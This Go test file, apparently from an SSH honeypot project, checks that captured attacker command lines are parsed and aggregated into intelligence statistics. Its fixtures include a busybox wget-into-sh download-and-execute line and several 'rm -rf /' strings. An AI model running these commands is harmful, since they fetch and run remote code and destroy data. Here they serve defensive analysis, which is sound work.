package store

import (
	"slices"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestCommandUses(t *testing.T) {
	for _, tt := range []struct {
		line string
		want []commandUse
	}{
		{"uname -s -m", []commandUse{{"uname", "-s -m"}}},
		{"cd /tmp; /bin/busybox wget http://x/y -O- | sh 2>&1 && rm -rf y", []commandUse{{"cd", ""}, {"wget", "-O-"}, {"sh", ""}, {"rm", "-rf"}}},
		{`echo "a; rm -rf /" > f`, []commandUse{{"echo", ""}}},
		{"LC_ALL=C sudo cat /proc/cpuinfo || ./x.sh", []commandUse{{"cat", ""}, {"./<dropped file>", ""}}},
		{"for i in 1 2; do id; done", []commandUse{{"id", ""}}},
		{"cat <<EOF\nrm -rf /\nEOF", []commandUse{{"cat", ""}}},
		{"$(<bad>) ", nil},
	} {
		if got := commandUses(tt.line); !slices.Equal(got, tt.want) {
			t.Errorf("commandUses(%q) = %q, want %q", tt.line, got, tt.want)
		}
	}
}

func TestIntel(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	now := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	for _, b := range []*ingest.SessionBundle{
		{
			SID: "a", User: "root", AuthMethod: "password", RemoteIP: "192.0.2.1", LocalAddr: "10.0.0.1:22",
			LoginCommand: "uname -a", ClientVersion: "SSH-2.0-Go", StartTime: now,
			Events:       []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a; uname -a"}},
			AuthAttempts: []ingest.AuthAttempt{{TS: now, LocalID: 1, RemoteIP: "192.0.2.1", User: "root", Method: "password", Secret: "pw", ClientVersion: "SSH-2.0-Go", Accepted: true}},
		},
		{
			SID: "b", User: "www", AuthMethod: "http/nextjs-action", RemoteIP: "192.0.2.2", LocalAddr: "10.0.0.1:3000",
			LoginCommand: "POST /x?y=1", ClientVersion: "curl/8", StartTime: now,
			Events: []ingest.Event{{TS: now, Kind: "http", Input: "POST /x?y=1"}, {TS: now, Kind: "cmd", Input: "id"}},
		},
	} {
		b.Sensor, b.Env, b.Hostname, b.EndTime = "s", "e", "h", now
		if _, _, err := st.IngestSession(ctx, b); err != nil {
			t.Fatal(err)
		}
	}
	got, err := st.Intel(ctx, now.Add(-time.Hour))
	if err != nil {
		t.Fatal(err)
	}
	labels := func(rows []StatRow) (out []string) {
		for _, r := range rows {
			out = append(out, r.Label)
		}
		return out
	}
	for _, tt := range []struct {
		name string
		rows []StatRow
		want []string
	}{
		{"users", got.Users, []string{"root"}},
		{"programs", got.Programs, []string{"id", "uname"}},
		{"invocations", got.Invocations, []string{"uname -a"}},
		{"ports", got.Ports, []string{"22/ssh", "3000/http"}},
		{"ssh clients", got.SSHClients, []string{"SSH-2.0-Go"}},
		{"user agents", got.UserAgents, []string{"curl/8"}},
		{"exploits", got.Exploits, []string{"http/nextjs-action"}},
		{"paths", got.Paths, []string{"POST /x"}},
		{"ips", got.IPs, []string{"192.0.2.1", "192.0.2.2"}},
	} {
		if !slices.Equal(labels(tt.rows), tt.want) {
			t.Errorf("%s = %q, want %q", tt.name, labels(tt.rows), tt.want)
		}
	}
	if got.Programs[1].Count != 1 {
		t.Errorf("uname counted %d times in one session", got.Programs[1].Count)
	}
	if later, err := st.Intel(ctx, now.Add(time.Hour)); err != nil || len(later.Programs)+len(later.Users)+len(later.IPs) != 0 {
		t.Errorf("empty window = %+v, %v", later, err)
	}
}
